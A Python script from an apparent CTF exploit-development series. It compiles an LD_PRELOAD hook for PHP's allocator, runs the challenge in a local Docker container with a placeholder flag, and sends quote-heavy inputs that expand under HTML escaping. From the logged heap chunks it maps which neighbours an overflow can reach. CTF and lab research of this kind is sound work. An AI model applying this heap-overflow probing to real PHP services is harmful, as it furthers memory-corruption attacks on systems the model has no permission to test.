#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import re
import subprocess
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
WORK = ROOT / "work"
JSON_OUT = ROOT / "76_reachable_chunk_content_probe.json"
TEXT_OUT = ROOT / "76_reachable_chunk_content_probe.out"
PRELOAD_C = WORK / "76_preload_dump.c"
PRELOAD_SO = WORK / "76_preload_dump.so"
CONTAINER = "xdd-codex08-dump"
REMOTE_LOG = "/tmp/codex76_dump.log"


def load_probe72():
    spec = importlib.util.spec_from_file_location("probe72", ROOT / "72_ldpreload_folio_alloc_logger.py")
    if spec is None or spec.loader is None:
        raise RuntimeError("cannot load probe72")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


probe72 = load_probe72()


C_SOURCE = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <fcntl.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

struct ent { void *ptr; size_t size; unsigned long seq; };
static struct ent ents[8192];
static __thread int guard;
static int log_fd = -2;
static unsigned long seq_no;

static int get_log_fd(void) {
    if (log_fd != -2) return log_fd;
    const char *path = getenv("CODEX76_LOG");
    if (!path || !*path) path = "/tmp/codex76_dump.log";
    log_fd = syscall(SYS_open, path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    return log_fd;
}

static const char *base_name(const char *s) {
    if (!s) return "?";
    const char *p = strrchr(s, '/');
    return p ? p + 1 : s;
}

static void caller_info(void *caller, const char **file_out, const char **sym_out) {
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (caller) dladdr(caller, &info);
    *file_out = base_name(info.dli_fname);
    *sym_out = info.dli_sname ? info.dli_sname : "?";
}

static size_t map_get(void *ptr) {
    if (!ptr) return 0;
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (ents[i].ptr == ptr) return ents[i].size;
    }
    return 0;
}

static void map_del(void *ptr) {
    if (!ptr) return;
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (ents[i].ptr == ptr) {
            ents[i].ptr = NULL;
            ents[i].size = 0;
            ents[i].seq = 0;
            return;
        }
    }
}

static void map_set(void *ptr, size_t size, unsigned long seq) {
    if (!ptr) return;
    map_del(ptr);
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (!ents[i].ptr) {
            ents[i].ptr = ptr;
            ents[i].size = size;
            ents[i].seq = seq;
            return;
        }
    }
}

static void hex_dump(char *out, size_t outsz, const unsigned char *p, size_t n) {
    static const char hx[] = "0123456789abcdef";
    if (!p || outsz < 3) {
        if (outsz) out[0] = 0;
        return;
    }
    size_t maxn = (outsz - 1) / 2;
    if (n > maxn) n = maxn;
    for (size_t i = 0; i < n; i++) {
        out[i*2] = hx[p[i] >> 4];
        out[i*2 + 1] = hx[p[i] & 15];
    }
    out[n*2] = 0;
}

static void log_line(const char *func, size_t a, void *ret, void *p1, void *caller, const char *dump) {
    const char *file = "?";
    const char *sym = "?";
    caller_info(caller, &file, &sym);
    int interesting = 0;
    if (strstr(file, "folio.so")) interesting = 1;
    if ((!strcmp(func, "_emalloc") || !strcmp(func, "_erealloc")) && a <= 10000) interesting = 1;
    if (!strcmp(func, "_efree") && a <= 10000) interesting = 1;
    if (!interesting) return;
    char buf[768];
    unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
    int n = snprintf(
        buf, sizeof(buf),
        "seq=%lu pid=%ld func=%s a=%zu ret=%p p1=%p caller=%p file=%s sym=%s dump=%s\n",
        seq, (long)getpid(), func, a, ret, p1, caller, file, sym, dump ? dump : "-"
    );
    int fd = get_log_fd();
    if (fd >= 0 && n > 0) syscall(SYS_write, fd, buf, (size_t)n);
}

void *_emalloc(size_t size) {
    static void *(*real_fn)(size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_emalloc");
    void *ret = real_fn ? real_fn(size) : NULL;
    if (!guard) {
        guard = 1;
        unsigned long seq = seq_no + 1;
        log_line("_emalloc", size, ret, NULL, __builtin_return_address(0), "-");
        map_set(ret, size, seq);
        guard = 0;
    }
    return ret;
}

void *_erealloc(void *ptr, size_t size) {
    static void *(*real_fn)(void *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_erealloc");
    void *ret = real_fn ? real_fn(ptr, size) : NULL;
    if (!guard) {
        guard = 1;
        unsigned long seq = seq_no + 1;
        log_line("_erealloc", size, ret, ptr, __builtin_return_address(0), "-");
        map_del(ptr);
        map_set(ret, size, seq);
        guard = 0;
    }
    return ret;
}

void _efree(void *ptr) {
    static void (*real_fn)(void *);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_efree");
    if (!guard) {
        guard = 1;
        size_t size = map_get(ptr);
        char dump[97];
        dump[0] = 0;
        if (ptr && size && size <= 10000) {
            size_t n = size < 48 ? size : 48;
            hex_dump(dump, sizeof(dump), (const unsigned char *)ptr, n);
        }
        log_line("_efree", size, ptr, ptr, __builtin_return_address(0), dump[0] ? dump : "-");
        map_del(ptr);
        guard = 0;
    }
    if (real_fn) real_fn(ptr);
}
'''


LINE_RE = re.compile(
    r"seq=(?P<seq>\d+) pid=(?P<pid>\d+) func=(?P<func>\S+) a=(?P<a>\d+) ret=(?P<ret>\S+) "
    r"p1=(?P<p1>\S+) caller=(?P<caller>\S+) file=(?P<file>\S+) sym=(?P<sym>\S+) dump=(?P<dump>\S+)"
)


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(ROOT.parents[2]), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def compile_preload() -> dict:
    WORK.mkdir(exist_ok=True)
    PRELOAD_C.write_text(C_SOURCE)
    p = run(
        [
            "/Users/jeromequeck/CTF/sandbox/box",
            str(ROOT),
            "bash",
            "-lc",
            "gcc -shared -fPIC -O2 -Wall -Wextra -o work/76_preload_dump.so work/76_preload_dump.c -ldl",
        ],
        timeout=60,
    )
    if p.returncode != 0 or not PRELOAD_SO.exists():
        raise RuntimeError(f"compile failed\nstdout={p.stdout}\nstderr={p.stderr}")
    return {"stdout": p.stdout, "stderr": p.stderr, "so_size": PRELOAD_SO.stat().st_size}


def start_stack() -> dict:
    for name in [CONTAINER, "xdd-codex08-liveness", "xdd-codex08-preload", "xdd-codex08-local"]:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p = run(
        [
            "docker", "run", "-d",
            "--name", CONTAINER,
            "--platform", "linux/amd64",
            "-v", f"{PRELOAD_SO}:/tmp/codex76_preload.so:ro",
            "-e", "LD_PRELOAD=/tmp/codex76_preload.so",
            "-e", f"CODEX76_LOG={REMOTE_LOG}",
            "-e", "PRIVATE_RECEIPT=NHNC{codex08_local_receipt_dom_clobber}",
            "-e", "STAMP_DIFFICULTY=1",
            "-p", "28080:8080",
            "-p", "28081:8081",
            probe72.IMAGE,
        ],
        timeout=40,
    )
    if p.returncode != 0:
        raise RuntimeError(f"docker run failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(80):
        status, _headers, _body = probe72.req("/")
        if status == 200:
            return {"container_id": p.stdout.strip()}
        time.sleep(0.25)
    raise RuntimeError("dump stack not ready")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def clear_log() -> None:
    docker_exec(": > " + REMOTE_LOG + "; chmod 666 " + REMOTE_LOG, timeout=10)


def read_log() -> str:
    return docker_exec("cat " + REMOTE_LOG + " 2>/dev/null || true", timeout=20).stdout


def ptr_int(s: str) -> int | None:
    if not s or s == "(nil)" or not s.startswith("0x"):
        return None
    return int(s, 16)


def parse(raw: str) -> list[dict]:
    events = []
    for line in raw.splitlines():
        m = LINE_RE.search(line)
        if not m:
            continue
        d = m.groupdict()
        d["seq"] = int(d["seq"])
        d["a"] = int(d["a"])
        d["ret_int"] = ptr_int(d["ret"])
        d["p1_int"] = ptr_int(d["p1"])
        events.append(d)
    return events


def escaped_len(data: bytes) -> int:
    total = 0
    for b in data:
        total += 6 if b in (ord("'"), ord('"')) else 5 if b == ord("&") else 4 if b in (ord("<"), ord(">")) else 1
    return total


def hex_to_preview(h: str) -> str:
    if not h or h == "-":
        return ""
    try:
        data = bytes.fromhex(h)
    except ValueError:
        return ""
    return "".join(chr(b) if 32 <= b < 127 else "." for b in data)


def cases() -> list[tuple[str, bytes]]:
    return [
        ("quotes_only_q512", b"'" * 512),
        ("quotes_len1800_q512", b"'" * 512 + (0x1800).to_bytes(2, "little")),
        ("quotes_only_q518", b"'" * 518),
        ("quotes_len1800_q518", b"'" * 518 + (0x1800).to_bytes(2, "little")),
    ]


def analyze(label: str, name: bytes, status: int, headers: dict, body: bytes, raw_log: str) -> dict:
    events = parse(raw_log)
    folio = [e for e in events if e["file"] == "folio.so" and e["func"] == "_emalloc"]
    if len(folio) < 3 or folio[0]["ret_int"] is None:
        return {"label": label, "status": status, "event_count": len(events), "error": "missing folio trio"}
    name_ptr = folio[0]["ret_int"]
    write_end = 0x18 + escaped_len(name) + 1
    active: dict[int, dict] = {}
    first_folio_seq = folio[0]["seq"]
    for e in events:
        if e["seq"] >= first_folio_seq:
            break
        if e["func"] in ("_emalloc", "_erealloc") and e["ret_int"] is not None:
            if e["func"] == "_erealloc" and e["p1_int"] is not None:
                active.pop(e["p1_int"], None)
            active[e["ret_int"]] = e
        elif e["func"] == "_efree" and e["p1_int"] is not None:
            active.pop(e["p1_int"], None)
    reachable = []
    for ptr, e in active.items():
        delta = ptr - name_ptr
        if 0 < delta <= write_end:
            frees = [f for f in events if f["func"] == "_efree" and f["p1_int"] == ptr]
            reachable.append(
                {
                    "ptr": e["ret"],
                    "size": e["a"],
                    "delta": delta,
                    "alloc_seq": e["seq"],
                    "alloc_file": e["file"],
                    "alloc_sym": e["sym"],
                    "free_dumps": [
                        {
                            "seq": f["seq"],
                            "size": f["a"],
                            "dump": f["dump"],
                            "preview": hex_to_preview(f["dump"]),
                            "file": f["file"],
                            "sym": f["sym"],
                        }
                        for f in frees[:4]
                    ],
                }
            )
    text = body.decode("utf-8", "replace")
    return {
        "label": label,
        "status": status,
        "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", headers.get("Content-Security-Policy", ""))),
        "event_count": len(events),
        "raw_len": len(name),
        "escaped_len": escaped_len(name),
        "write_end_delta": write_end,
        "name_alloc": {"seq": folio[0]["seq"], "size": folio[0]["a"], "ret": folio[0]["ret"]},
        "body_len": len(body),
        "body_amp039_count": text.count("&#039;"),
        "body_has_csp_text": "Content-Security-Policy" in text,
        "reachable": reachable,
    }


def main() -> int:
    probe72.ensure_dist_and_image()
    compile_info = compile_preload()
    start_info = start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(cases()):
            loc = probe72.create_note(name, b"", f"codex76-{idx}")
            clear_log()
            status, headers, body = probe72.req(loc + "&" + urllib.parse.urlencode({"carry": "CARRY76"}), timeout=6)
            raw = read_log()
            (WORK / f"76_dump_{label}.log").write_text(raw)
            results.append(analyze(label, name, status, headers, body, raw))
    finally:
        stop_stack()

    summary = {
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r.get("status")) for r in results)),
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# reachable chunk content probe",
        f"case_count={summary['case_count']} status_counts={summary['status_counts']}",
    ]
    for r in results:
        lines.append(
            f"{r['label']}: status={r.get('status')} normal_nonce={r.get('normal_nonce')} "
            f"raw={r.get('raw_len')} esc={r.get('escaped_len')} write_end={r.get('write_end_delta')} "
            f"body_amp039={r.get('body_amp039_count')} reachable={r.get('reachable')}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
